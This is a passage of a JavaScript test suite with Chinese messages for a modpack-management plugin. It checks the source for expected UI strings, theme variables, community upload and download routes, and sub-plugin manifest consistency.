  // 2) 类型清单来自目录模块，服务端不再抄第二份
  assert(server.includes('const allowedCategories = new Set(CATEGORY_FALLBACK.map((item) => item.label))'), '类型白名单由目录常量生成，不在服务端另抄一份')
  assert(catalogLib.includes("{ id: 'sink', label: '水槽' }"), '水槽要留一个，上传页选它时服务端也认')
  // 3) 取消的上传任务停在 cancelled，不翻成 failed
  assert(server.includes("if (error && error.name === 'JobCancelled') {\n          job.status = 'cancelled'") || server.includes("job.status = 'cancelled'\n          job.note = '已取消（没有开 PR）'"), '取消的任务要标成 cancelled，别翻成失败')
  // 4) fork 里已有同名条目/包时提前给能照做的话，而不是 GitHub 的 "sha wasn't supplied"
  assert(github.includes('const ensureFresh = async (filePath, what) =>'), '放文件前先查同名')
  assert(/已?经?有' \+ what|（[^）]*里已经有/u.test(github) || github.includes("'里已经有' + what"), '同名时要说清怎么办')
  assert(github.includes("where.label + '里已经有' + what"), 'fork 与上游两处都要查同名，并在报错里说清是哪一处')
  // 5) 分支建不出来不能继续（原来撞名 5 次后会拿不存在的分支去写文件）
  assert(github.includes('let branchReady = false'), '分支创建要记成功与否')
  assert(github.includes('分支建不出来（连续 5 次撞名）'), '分支建不出来要明确报错')
})

test('打包版本只记客户端给的那一版，不向 registry 校验；兼容建议跟打包策略走', () => {
  const pack = fs.readFileSync(new URL('../lib/pack.mjs', import.meta.url), 'utf8')
  assert(!/Object\.keys\(versions\)\[0\]/u.test(pack), '不能再用 versions 的第一个键当版本（那是最老的版本）')
  assert(!pack.includes('npmMetadata'), '打包时不再向 registry 要元数据')
  assert(!pack.includes("import { npmMetadata }"), '不再 import registry 元数据')
  assert(!pack.includes("'dist-tags'"), '打包不再看 dist-tags（市场身份在安装时联网确认）')
  assert(/parseSpecVersion/u.test(pack), '要从 名字@版本 里解析版本号')
  assert(pack.includes('客户端给什么版本号就记什么'), '注释说明打包器不替注册表当裁判')
  const compat = fs.readFileSync(new URL('../lib/compat.mjs', import.meta.url), 'utf8')
  assert(!compat.includes('没有 dsh 段'), '没有 dsh 段不再算建议')
  assert(!compat.includes('not-bundle'), '去掉 not-bundle 判定')
  assert(/const canCarry = format === 'full' \|\| format === 'hybrid'/u.test(compat), '建议按策略给')
  assert(compat.includes('轻量包只记版本、不带别的东西'), '轻量包的依赖建议要写清楚')
  assert(/if \(canCarry && !plugin\.license\)/u.test(compat), '轻量包不再提许可证')
})

await testAsync('社区资源：恢复快照后，搜索框里的字与详情页跟上次一样', async () => {
  const source = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const React = {
    createElement: (type, props, ...children) => ({ el: true, type, props: props || {}, children: children.flat(Infinity) }),
    useState: (init) => [typeof init === 'function' ? init() : init, () => {}],
    useEffect: () => {},
    useLayoutEffect: () => {},
    useCallback: (fn) => fn,
    useMemo: (fn) => fn(),
    useRef: (value) => ({ current: value }),
    Fragment: 'fragment',
  }
  let mod = null
  const win = { __ModuleLoader__: { load: ({ factory }) => { mod = factory((name) => {
    if (name === 'react') return React
    throw new Error('unexpected require: ' + name)
  }) } } }
  new Function('window', 'document', source)(win, { createElement: () => ({}), head: { appendChild() {} }, body: {} })
  assert(mod && mod.__marketUi, '要导出 __marketUi 供自测')

  const seen = []
  const render = (node, depth = 0) => {
    if (depth > 400 || node === null || node === undefined || typeof node === 'boolean') return
    if (typeof node === 'string' || typeof node === 'number') return
    if (Array.isArray(node)) { for (const child of node) render(child, depth + 1); return }
    if (!node.el) return
    seen.push(node)
    if (typeof node.type === 'function') { render(node.type({ ...node.props, children: node.children }), depth + 1); return }
    for (const child of node.children) render(child, depth + 1)
  }
  const status = {
    ok: true, dshVersion: '0.0.0', pluginVersion: '0.1.3', profile: 'desktop',
    installed: [], installedTotal: 0, bundled: [], history: [],
    catalog: { present: true, categories: [], count: 0, pageSizeDefault: 20 },
    config: { catalogPageSize: 20, showInSettings: true, showInSidebar: true, showInPluginsTab: false, showModpackMarket: true },
    placements: { settings: true, sidebar: true, pluginsTab: false },
    market: { installed: true },
  }

  // 上次停在「插件」，搜索框里写着「记忆」，列表已经读到一条
  mod.__marketUi.value = {
    kind: 'plugin',
    pack: null,
    plugin: {
      query: '记忆', category: 'all', sort: 'market',
      items: [{ name: 'dsh-plugin-memory', title: '记忆插件', category: 'memory', categoryLabel: '记忆', description: '长期记忆', version: '0.21.0' }],
      total: 1, page: 1, hasMore: false, chips: [{ id: 'all', label: '全部', count: 1 }],
    },
  }
  render(mod.MarketPanel({ status, onGoInstall: () => {} }))
  const searchBox = seen.find((n) => n.type === 'input' && n.props.type === 'search')
  assert(searchBox && searchBox.props.value === '记忆', '搜索框里的字要恢复成上次的「记忆」')
  const text = seen.map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(text.includes('记忆插件'), '上次读到的列表也要在')

  // 上次停在「整合包」的详情页，搜索框里写着「基础」
  seen.length = 0
  mod.__marketUi.value = {
    kind: 'modpack',
    plugin: mod.__marketUi.value.plugin,
    pack: {
      dataReady: true, view: 'detail', query: '基础', category: 'all', sort: 'new',
      summary: { present: true, count: 1, categories: [{ label: '水槽', count: 1 }] },
      items: [], total: 1, page: 1, hasMore: false,
      detail: { id: 'test-basic', name: '测试基础包', category: '水槽', file: 'packs/test-basic.dshpack', sha256: 'a'.repeat(64), size: 12744, pluginCount: 9, plugins: [{ name: 'dsh-context', latest: true }] },
    },
  }
  render(mod.MarketPanel({ status, onGoInstall: () => {} }))
  const text2 = seen.map((n) => (Array.isArray(n.children) ? n.children.join(' ') : '')).join(' ')
  assert(text2.includes('测试基础包'), '上次打开的详情要还在，不用重新点一遍')
  assert(text2.includes('下载码'), '详情还是详情，不是回到列表')
  assert(text2.includes('本机情况'), '详情里要有「本机情况」')
  assert(text2.includes('缺 1 个'), '本机没装的那个插件要算成缺 1 个（不下载包也算得出来）')
  assert(text2.includes('包里没有单独的配置改动'), '目录里没有配置就明说')
  // 回列表时，整合包层的搜索框文字也要还在
  seen.length = 0
  mod.__marketUi.value = { ...mod.__marketUi.value, pack: { ...mod.__marketUi.value.pack, view: 'list' } }
  render(mod.MarketPanel({ status, onGoInstall: () => {} }))
  const box2 = seen.find((n) => n.type === 'input' && n.props.type === 'search')
  assert(box2 && box2.props.value === '基础', '整合包列表的搜索框也要恢复上次的字')
})

test('社区整合包列表不标已装，详情里按目录清单看本机缺哪些插件与包内特殊配置', () => {
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 详情只读目录（packs.json）里的清单，不再为了看一眼去下载包
  assert(!server.includes('/api/market/peek'), '不该再有 peek 路由（看详情不需要下载包）')
  const catalog = fs.readFileSync(new URL('../lib/modpack-catalog.mjs', import.meta.url), 'utf8')
  assert(catalog.includes('hasSpecialConfig'), '目录条目要带「带没带特殊配置」')
  assert(catalog.includes('configPlugins'), '目录条目要带哪些插件带配置')
  assert(cli.includes('packPlugins = (detail && Array.isArray(detail.plugins))'), '按目录里的插件清单算')
  assert(cli.includes('installedNames'), '与本机已装对表')
  assert(cli.includes('packMissing'), '要算出缺哪些')
  assert(cli.includes('"本机情况"'), '详情要有「本机情况」这块')
  assert(cli.includes('包里带了特殊配置'), '带配置时要明说')
  assert(cli.includes('包里没有单独的配置改动'), '不带配置时也要说清')
  assert(!cli.includes('正在看一眼这个包'), '不该再出现「正在看一眼这个包」')
  assert(!cli.includes('不进安装流程、不改本机任何东西'), '那句自我说明也去掉')
  // 列表那一层的「已装 / 部分已装」必须真的没了
  assert(!cli.includes('"部分已装"'), '列表不再显示「部分已装」')
  assert(!cli.includes('pack.installed && pack.installed.all'), '列表不再显示「已装」')
})

test('社区下载的包落到插件自己的 packs 目录，安装页能从「已下载」直接选', () => {
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  // 下载成功后写一份到 packs：token 只在内存，重启后这份还在
  assert(server.includes('savedPath'), '下载响应要带存盘路径')
  assert(server.includes('market save '), '存盘要写日志')
  assert(server.includes('packs/remove'), '要有删除已下载包的接口')
  assert(cli.includes('pickDownloaded'), '安装页要能直接选已下载的包')
  assert(cli.includes('removeDownloaded'), '已下载列表要能删')
  assert(cli.includes('已下载的整合包'), '安装页要有「已下载的整合包」这张卡')
  assert(cli.includes('在「社区资源」里点「下载并安装」'), '空态要说明包会存到这里')
})

test('下载到本地 / 下载并安装是两个按钮，自动清包与打开文件夹都接上了', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const store = fs.readFileSync(new URL('../lib/store.mjs', import.meta.url), 'utf8')
  assert(cli.includes('"下载到本地"'), '详情要有「下载到本地」')
  assert(cli.includes('download(pack, true)'), '下载到本地走 saveOnly')
  assert(cli.includes('saveOnly: true'), '要真的把 saveOnly 传给服务端')
  assert(store.includes('autoClearPack: false'), '自动清包默认关闭')
  assert(server.includes("config.autoClearPack === true"), '装完按设置清包')
  assert(server.includes("route('/dsh-modpack-kit/api/packs/open'"), '要有打开下载文件夹的接口')
  assert(cli.includes('打开整合包下载文件夹'), '设置里要有这个按钮')
  assert(cli.includes('装完自动清除安装包（默认关闭）'), '设置里要有自动清包开关')
})

test('上传页能加封面、能本地预览，警告写在界面上', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  const github = fs.readFileSync(new URL('../lib/github.mjs', import.meta.url), 'utf8')
  assert(cli.includes('封面图（可选）'), '上传页要有封面这一步')
  assert(cli.includes('严禁上传与整合包无关、侵权或违规的图片'), '要有严禁乱传的警告')
  assert(cli.includes('300 KB'), '大小限制要写出来')
  assert(cli.includes('previewLocal'), '要有本地预览按钮')
  assert(cli.includes('/market/preview'), '预览走本地模拟接口')
  assert(server.includes("communityRoute('/dsh-modpack-kit/api/market/preview'"), '服务端要有预览接口')
  assert(server.includes('COVER_MAX_BYTES'), '封面大小服务端也要拦')
  assert(github.includes('coverPath'), '推 PR 时要能带上封面')
})

test('装完 / 更新完不用手点刷新，列表自己重读（点完按钮状态就变）', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const source = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(source.includes('const [watching, setWatching] = useState(false)'), '要有一个「盯着后台任务」的开关')
  assert(source.includes('fetch(API + "/jobs")'), '要轮询任务队列，别靠人点刷新')
  assert(/\["install", "update", "reinstall", "remove", "backup"\]/.test(source), '装 / 更新 / 重装 / 删除 / 备份跑完都算')
  assert(source.includes('setWatching(false)') && source.includes('await load(true)'), '跑完要自己重读列表')
  assert(source.includes('done.data.verifiedNames'), '跑完还要按真实版本核对一遍')
  assert((source.match(/if \(res\.job\) setWatching\(true\)/g) || []).length >= 2, '一键更新与重装都要开始盯')
  const server = fs.readFileSync(path.join(root, 'index.js'), 'utf8')
  assert(server.includes('names: targets.map((item) => item.name)'), '一键更新要回 job')
  assert(server.includes('json(res, 200, { ok: true, job: publicJob(job), target })'), '重装要回 job')
})

test('点一下配色就换：不等刷新，选中状态的按钮当场跟着变', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(cli.includes('const localTheme = (cfg) =>'), '客户端要能自己算一份主题，老宿主也能当场换')
  assert(cli.includes('else if (data.config) setLiveTheme({ theme: localTheme(data.config)'), '回包里没带 theme 也要当场换')
  assert(cli.includes('(liveTheme.value && liveTheme.value.theme) || localTheme(cfg)'), '设置页的当前主题要优先用 live，没有就按本地配置算')
  assert(/const on = String\(cfg\.themeId \|\| theme\.id \|\| "forest"\) === preset\.id/.test(cli), '选中的预设要由配置决定（配置缺失时退当前主题，不能写死某个预设）')
})

test('第二个颜色（附属色）在界面上真的看得见：胶囊、进度条、页签下沿、开关、章节条', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(cli.includes('const chipOn = { ...chipBtn, color: "var(--mp-accent-strong'), '选中的胶囊要用附属色')
  assert(cli.includes('var(--mp-accent, #16C2C8) 100%)'), '进度条要是主色到附属色的渐变')
  assert(!cli.includes('inset 0 -2.5px 0 0'), '选中的页签要纯色，不要底部那条色线')
  assert(cli.includes('accentColor: "var(--mp-accent, var(--dsw-alias-brand-primary, #16C2C8))"'), '开关 / 复选框要跟着附属色走，经典模式退回宿主主色')
  assert(cli.includes('borderColor: "var(--mp-accent-soft, #D7F6F8)"'), '设置页的章节条要用附属色')
  // 主人明确说过：卡片左边那条竖线不要；附属小插件卡改成标题前一颗小圆点，原生模式下圆点走宿主文字色
  assert(!cli.includes('borderLeft: "3px solid'), '卡片左侧不该再有竖色条')
  assert(cli.includes('background: subTone(sub, props)'), '附属小插件卡要改成小圆点，而不是左侧色条')
  assert(cli.includes('if (props && props.native) return "var(--mp-muted'), '原生模式下圆点不能硬上我们自己的颜色')
})

test('界面预览工具能真的渲染出面板（不再只靠源码里 grep）', () => {
  const html = renderPanel('SettingsPanel', {
    status: {
      dshVersion: '0.3.0', installed: [], pluginVersion: '0.3.0', uiStyle: 'new',
      theme: null, themePresets: [], subplugins: [], placements: { sidebar: true, settings: true },
      config: { uiStyle: 'new', themeId: 'mist', themePrimary: '', themeAccent: '', showSubplugins: true },
    },
    onOpenTree: () => {},
  })
  assert(html.includes('界面风格'), '预览里要能看见「界面风格」')
  assert(html.includes('配色与外观'), '预览里要能看见「配色与外观」')
  assert(html.includes('测试模式'), '预览里要能看见「测试模式」')
  assert(html.includes('var(--mp-'), '样式里要真的引用主题变量')
})

test('换主题不等渲染、不等刷新：直接把变量写到样式表与 html 上', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(cli.includes('const applyThemeVars = (vars) =>'), '要有一个统一的「把变量写进界面」的函数')
  assert(cli.includes('document.documentElement.style') && cli.includes('setProperty(key, value)'), '除了 <style> 还要写一份行内变量，浮层与 shadow 才能继承到')
  assert(/applyThemeVars\(classic \? null : \(Object\.keys\(next\.theme\.vars/u.test(cli), 'setLiveTheme 里当场写，不等 Page 重渲染（原生模式改指宿主变量）')
  assert(/applyThemeVars\(classicUi \? CLASSIC_VARS : /u.test(cli), 'Page 首次加载也走同一个函数，经典模式注入的是「朴素变量」')
  assert(cli.includes('}, [themeVars, classicUi])'), '切到自定义改了色也要重跑（只盯 id 不会动）')
  assert(cli.includes('clearThemeVars'), '跟宿主原生 / 经典界面时要能删干净')
  assert(cli.includes('const CLASSIC_VARS = {'), '经典模式要有自己那套「朴素」变量')
  // 卡片底色：能单独设，留空就跟主题的白卡
  {
    const plainCard = themeVars(themeOf({ themeId: 'mist' }))
    assertEqual(plainCard['--mp-card'], '#ffffff', '不填卡片底色时是白卡')
    const custom = themeOf({ themeId: 'mist', themeCard: '#f3f0ff' })
    const vars = themeVars(custom)
    assertEqual(vars['--mp-card'], '#f3f0ff', '填了卡片底色就用它当 --mp-card')
    assert(vars['--mp-card-soft'] !== '#ffffff', '卡片底色的次要色要在它上面算，不是硬白')
    assertEqual(themeVars(themeOf({ themeId: 'mist', themeCard: 'blue' }))['--mp-card'], '#ffffff', '看不懂的颜色忽略、退回白卡')
    const cfg = clampConfig({ themeCard: '#ff0000' })
    assertEqual(cfg.themeCard, '#ff0000', '配置里认 #rrggbb 的卡片底色')
    assertEqual(clampConfig({ themeCard: 'red' }).themeCard, '', '配置里不认的卡片底色清空')
    assert(cli.includes('setField("themeCard"'), '设置页要有卡片底色输入框')
    assert(cli.includes('themeCard: String(cfg.themeCard || "")'), '套用自定义要把卡片底色一起交上去')
    assert(cli.includes('"--mp-card": cardColor'), '本地兜底算法也要认卡片底色')
  }
  // 存下来的自定义配色：最多两套，themeId 用 saved:1 / saved:2 指过去
  {
    const cfg = clampConfig({
      themeId: 'saved:2',
      customThemes: [
        { primary: '#112233', accent: '#445566', card: '' },
        { primary: '#778899', accent: 'blue', card: '#ABCDEF' },
        { primary: '#999999', accent: '#888888' },
        { primary: 'nope' },
      ],
    })
    assertEqual(cfg.customThemes.length, 2, '自定义配色最多留两套')
    assertEqual(cfg.customThemes[1].accent, '#778899', '附属色看不懂就用主色顶上')
    assertEqual(cfg.customThemes[1].card, '#ABCDEF', '卡片底色合法就留着')
    assertEqual(cfg.themeId, 'saved:2', 'themeId 允许 saved:1 / saved:2')
    assertEqual(clampConfig({ themeId: 'saved:3' }).themeId, 'forest', '越界的 saved:N 退回预设')
    const theme = themeOf(cfg)
    assertEqual(theme.primary, '#778899', 'saved:2 指到第二套配色')
    assertEqual(theme.card, '#ABCDEF', 'saved 的卡片底色也带出来')
    assertEqual(themeOf({ themeId: 'saved:1', customThemes: [] }).id, 'forest', '存的那套没了就退回预设')
    assert(cli.includes('const savedThemes = Array.isArray(cfg.customThemes)'), '设置页要读存下来的配色')
    assert(cli.includes('const saveTheme = () =>'), '要有「存成自定义」的动作')
    assert(cli.includes('const removeSaved = (index) =>'), '存下来的配色要能删')
    assert(cli.includes('"存成自定义（" + savedThemes.length + "/2）"'), '按钮上要显示已存几套（最多两套）')
    assert(cli.includes('themeId: "saved:" + next.length'), '存完之后直接切到那套')
    assert(cli.includes('patch({ themeId: preset.id, themePrimary: String(preset.primary || "")'), '点预设卡要把颜色填到输入框并立刻套用')
  }
  // 原生模式的面板卡：社区 / 插件管理两页也要有外壳，只有经典才真的不套
  assert(cli.includes('const panelSurface = props.plain === true'), '原生模式也要套面板卡，别只判主题是否上色')
  // 启停：统一走本插件后端（先同步宿主插件管理，再写配置层与停用名单），不再直接先调市场热切换
  assert(cli.includes('api("/plugins/toggle", { name: item.name, enabled: want })'), '启停要走本插件统一接口，避免市场与后端状态不一致')
  assert(!cli.includes('fetch("/dsh-market/toggle"'), '不再先调插件市场热切换接口，避免两处状态对不上')
  const srvToggleTest = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(srvToggleTest.includes('testModeOn(config)'), '测试模式由后端统一拦截，不真改插件状态')
  assert(cli.includes('}, 8000)'), '插件管理页要静默跟一次市场那边的启停变化')
  // 悬浮窗整块用附属色打底：底色、字色、进度条、按钮都要跟着换，不能只换一层皮
  assert(cli.includes('const dockBg = "var(--mp-accent'), '悬浮窗要用附属色打底')
  assert(cli.includes('const dockInk = "var(--mp-on-accent'), '悬浮窗文字要用 on-accent，深色附属色下才看得见')
  assert(cli.includes('const dockChip = { ...chipBtn, color: dockInk'), '悬浮窗里的按钮要跟着 on-accent')
  assert(cli.includes('const track = props.track ||'), '进度条要能传轨道底色，附属色底上默认淡蓝轨道看不见')
  assert(cli.includes('track: "rgba(255,255,255,.3)"'), '悬浮窗里的进度条要用半透明白轨道')
  assert(cli.includes('exports.CLASSIC_VARS = CLASSIC_VARS'), '预览器要能拿经典那套变量出图，否则看到的还是主题色')
  // 悬浮窗（胶囊 + 展开面板）也得吃主题，并且经典模式下跟着朴素
  assert(cli.includes('const dockBg = "var(--mp-accent'), '悬浮窗底色改成附属色了，这里断言要跟着换')
  assert(cli.includes('boxShadow: "var(--mp-shadow-strong, 0 10px 30px rgba(0,0,0,.35))"'), '悬浮窗阴影要跟主题走')
  // 插件管理行里不要再把组名当词条重复
  assert(!cli.includes('item.group ? chipTag(item.group, "") : null'), '组名已经是分组标题，不该再当词条')
  for (const mark of ['"--mp-card": "transparent"', '"--mp-radius": "0px"', '"--mp-shadow": "none"', '"--mp-page-grad": "none"', '"--mp-header": "transparent"']) {
    assert(cli.includes(mark), '经典模式必须把这些美化项撤掉：' + mark)
  }
  assert(cli.includes('? CLASSIC_VARS : (Object.keys(themeVars || {}).length ? themeVars : hostVarsFor(themeNow))'), '三种界面风格要各走各的注入（经典 / 主题 / 原生）')
})

test('整片铺色：两屏的根都铺渐变，浮层与弹窗优先主题卡片色（暗色主题下不再深底深字）', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  const grads = (cli.match(/var\(--mp-page-grad, linear-gradient/gu) || []).length
  assert(grads >= 2, '侧栏一屏与插件页一屏都要铺，实际只有 ' + grads + ' 处')
  assert(cli.includes('minHeight: "100%"') && cli.includes('minHeight: "100vh"'), '铺色要保证铺满可视区，不能只在内容高度里')
  assert(cli.includes('backgroundAttachment: "local"'), '长页面滚动时渐变要跟着内容走')
  assert(cli.includes('background: "var(--mp-card, var(--dsw-alias-bg-base'), '浮层面板要先用主题卡片色')
  assert(cli.includes('background: "var(--mp-card, var(--dsw-alias-bg-layer-1'), '小弹窗也要先用主题卡片色')
  assert(!cli.includes('background: "var(--dsw-alias-bg-base, var(--mp-'), '不能倒过来：宿主底色优先会让暗色主题里变深底')
})

test('以后新加界面也得吃主题：lint 会拦住写死的色号', () => {
  const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
  const lint = fs.readFileSync(path.join(root, 'dev/tools/lint.mjs'), 'utf8')
  assert(lint.includes('写死的颜色'), 'lint 要有一节专门报写死的颜色')
  assert(lint.includes('lint-allow-color'), 'canvas 这类不解析 var() 的地方要给一个就地豁免的口子')
  assert(lint.includes("path.relative(root, file) + ':' + (index + 1)"), '报错要带文件与行号，方便改')
  const cli = fs.readFileSync(path.join(root, 'client.js'), 'utf8')
  assert(!/background: "#fff"/u.test(cli), '界面里不该再有写死的白底')
})

test('安装/导入：从本机文件读取只切换来源，不主动弹出选择器', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('onClick: () => setSource({ ...source, kind: "file" })'), '点「从本机文件读取」只切到文件来源')
  assert(!/setSource\(\{ \.\.\.source, kind: "file" \}\)\s+if \(fileRef\.current\) fileRef\.current\.click\(\)/u.test(cli), '点本机文件不主动打开文件选择器')
  assert(cli.includes('busy === "upload" ? "读取中…" : "选择文件…"'), '本地文件区保留显式「选择文件…」按钮')
  assert(cli.includes('onClick: () => { if (fileRef.current) fileRef.current.click() }'), '显式按钮才触发文件选择器')
})
test('安装/导入：拖入 .dshpack 自动识别，拖动时显示青绿色虚线识别区', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('function isDesktopClient()') && cli.includes('/Electron\\//i.test(navigator.userAgent') && cli.includes('window.process.versions.electron'), '用 Electron 环境特征区分本地客户端与网页端')
  assert(cli.includes('if (typeof window === "undefined" || isDesktopClient()) return undefined'), '本地客户端不注册拖放监听、不显示识别区')
  assert(cli.includes('isDesktopClient() ? "" : "或者把文件拖到界面上。"'), '本地客户端不显示拖入提示')
  assert(cli.includes('"dragenter"') && cli.includes('"dragover"') && cli.includes('"dragleave"') && cli.includes('"drop"'), '整页要接住整组拖放事件')
  assert(cli.includes('window.addEventListener("dragover", onOver, true)') && cli.includes('e.preventDefault()'), '整页 dragover 要 preventDefault，不能显示禁止光标')
  assert(cli.includes('e.dataTransfer.dropEffect = "copy"'), '拖动时显示可放置光标')
  assert(cli.includes('offerDroppedPack(file)') && cli.includes('pickFile(file)'), '拖放落下的文件切到安装页后走同一条 pickFile 识别流程')
  assert(cli.includes('setTab("install")'), '在任意页签松手后自动切到安装页')
  assert(cli.includes('整合包拖到这里'), '拖动时提示「整合包拖到这里」')
  assert(cli.includes('2px dashed rgba(22, 194, 200') && cli.includes('rgba(22, 194, 200, 0.16)'), '识别区是青绿色透明底 + 虚线边框')
  assert(cli.includes('if (!/\\.dshpack$/i.test(file.name || ""))') || cli.includes('只认 .dshpack 整合包'), '仍由 pickFile 限制只认 .dshpack')
})
test('安装/导入：不再提供「只演练不落地」选项，旧草稿和请求里也不带 dryRun', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(!cli.includes('只演练不落地'), '安装页不再显示只演练不落地开关')
  assert(!cli.includes('options.dryRun'), '安装页按钮和状态不再依赖 dryRun')
  assert(cli.includes('delete saved.dryRun'), '旧安装草稿里残留的 dryRun 要清掉')
  assert(cli.includes('delete installOptions.dryRun'), '安装请求不携带 dryRun')
})
test('社区资源是附属小插件：有自己一层代码与接口，关掉就整层下线', () => {
  const manifestPath = new URL('../community/manifest.json', import.meta.url)
  const manifest = JSON.parse(fs.readFileSync(manifestPath, 'utf8'))
  assertEqual(manifest.id, 'dsh-modpack-community', '小插件 id')
  assertEqual(manifest.apiVersion, 1, '契约版本')
  assert(Array.isArray(manifest.routes) && manifest.routes.length >= 9, '小插件接口清单要在 manifest 里')
  assert(manifest.routes.every((p) => p.startsWith('/dsh-modpack-kit/api/')), '接口都挂在同一前缀下')

  const lib = fs.readFileSync(new URL('../lib/community.mjs', import.meta.url), 'utf8')
  assert(lib.includes('export function resolveCommunity'), '要有宿主侧解析')
  assert(lib.includes("mode: 'external'"), '允许外部实现')
  assert(lib.includes('apiVersion <= apiVersion'), '外部实现只认不高于宿主的契约')

  const server = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(server.includes('const communityRoute ='), '要有统一的社区路由包装')
  assert(server.includes('已关闭（附属小插件没启用）'), '关掉时回 404 并说明')
  assert(server.includes('const mountLazySub = (id) =>'), '自带接口表的附属小插件要能整表挂上（按需加载）')
  assert(server.includes("mountLazySub('dsh-modpack-plugin-tree')") && !server.includes("mountLazySub('dsh-modpack-annotate')"), '只有插件树作为附属小插件走 mountLazySub')
  assert(server.includes("'/dsh-modpack-kit/api/annotate/tree'") && server.includes("'/dsh-modpack-kit/api/annotate/check'"), '代码标注保留为内部工具接口')
  assert(server.includes("import('./annotate/index.mjs')") && server.includes("import('./plugin-tree/index.mjs')"), '内部标注与插件树的实现仍按需加载')
  assert(!server.includes("from './plugin-tree/index.mjs'"), '插件树不该在启动时静态 import')
  assert(server.includes('community: (() => {'), 'status 要公开 community')
  const wrapped = (server.match(/communityRoute\('/gu) || []).length
  assertEqual(wrapped, 9, '九条社区接口都要走包装')

  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(cli.includes('const toggleSub = async'), '附属小插件开关要有设置页本地乐观更新入口')
  assert(cli.includes('hasCfgKey ? props.cfg[key] !== false : sub.enabled !== false'), '开关显示要跟着设置页 cfg 走')
  assert(cli.includes('社区资源小插件：MarketPanel'), '代码里要标出小插件区块')
})
test('社区资源设置并入附属小插件卡：设置页不再单开社区分支，功能页保留', () => {
  const cli = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(!cli.includes('id: "mp-set-market"'), '设置页不该再单独的社区资源卡片')
  assert(!cli.includes('"社区资源（附属功能）"'), '设置页不该再出现社区资源（附属功能）标题')
  const settingsNav = (cli.split('\n').find((line) => line.includes('const SETTINGS_NAV =')) || '')
  assert(settingsNav && !settingsNav.includes('"market"'), '设置页章节跳转不该再指向已移除的社区分支')
  assert(!settingsNav.includes('"paths"'), '设置页章节跳转不该再指向已移除的位置区')
  assert(!cli.includes('id: "mp-set-paths"'), '设置页不该再显示位置卡片')
  assert(!cli.includes('卸载临时文件：删掉 vendor 目录即可'), '位置卡片里的提示也要一并移除')
  assert(!cli.includes('isCommunity && props.cfg'), '附属小插件卡里不再塞社区专属设置块')
  assert(cli.includes('打开整合包下载文件夹') && cli.includes('装完自动清除安装包'), '社区下载与安装设置要在对应位置保留')
  assert(cli.includes('自动更新（小时）同时管插件目录和整合包目录'), '自动更新小时要统一到插件目录设置')
  assert(cli.includes('setField("catalogRefreshHours"') && !cli.includes('modpackRefreshHours'), '自动更新小时统一走 catalogRefreshHours')
  assert(cli.includes('const ok = await patch({ [key]: value })'), '附属开关失败时要能回滚')
  assert(cli.includes('if (!ok) {') && cli.includes('setCfg(prevCfg)'), '附属开关失败要恢复旧 cfg')
  assert(cli.includes('MarketPanel') && cli.includes('h(MarketPanel'), '社区资源功能页本身必须保留')
})
testAsync("附属小插件：manifest 里登记的接口和模块实际挂的接口必须一致", async () => {
  // 插件树懒加载是拿 manifest 的 routes 去注册路由的，两边一旦漂移，接口就会静默 404。
  // 代码标注已移出附属小插件，不再有 manifest；它的内部路由由 index.js 直接登记。
  const root = new URL('..', import.meta.url)
  const cases = [
    ['plugin-tree', './plugin-tree/index.mjs', 'treeRoutes', (mod) => mod.treeRoutes({ root: fileURLToPath(root), context: () => ({ profileDir: '/nonexistent', config: {} }) })],
  ]
  for (const [dir, spec, fn, build] of cases) {
    const manifest = JSON.parse(fs.readFileSync(new URL('../' + dir + '/manifest.json', import.meta.url), 'utf8'))
    const mod = await import(new URL('../' + dir + '/index.mjs', import.meta.url).href)
    assert(typeof mod[fn] === 'function', dir + ' 要导出 ' + fn)
    const table = build(mod)
    const live = table.map((item) => '/dsh-modpack-kit/api' + item.path).sort()
    const listed = [...manifest.routes].sort()
    assertEqual(live.join(','), listed.join(','), dir + ' 的 manifest.routes 要与模块接口表一致')
  }
  const subsSource = fs.readFileSync(new URL('../lib/subplugins.mjs', import.meta.url), 'utf8')
  assert(!subsSource.includes('dsh-modpack-annotate') && !subsSource.includes("dir: 'annotate'"), '代码标注不在附属小插件登记表里')
})
test("页面状态：离开再回来保留原样，只有上传凭据不保留", () => {
  const src = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(!src.includes('改一下词条（可不改）'), '标题里不该再带「（可不改）」')
  assert(src.includes('stepCard(3, "改一下词条"'), '第三步标题应为「改一下词条」')
  // 页签 + 安装页草稿：模块级快照，离开插件页再回来还在
  assert(src.includes('const pageUi = { tab: "pack"'), '应有页面级快照')
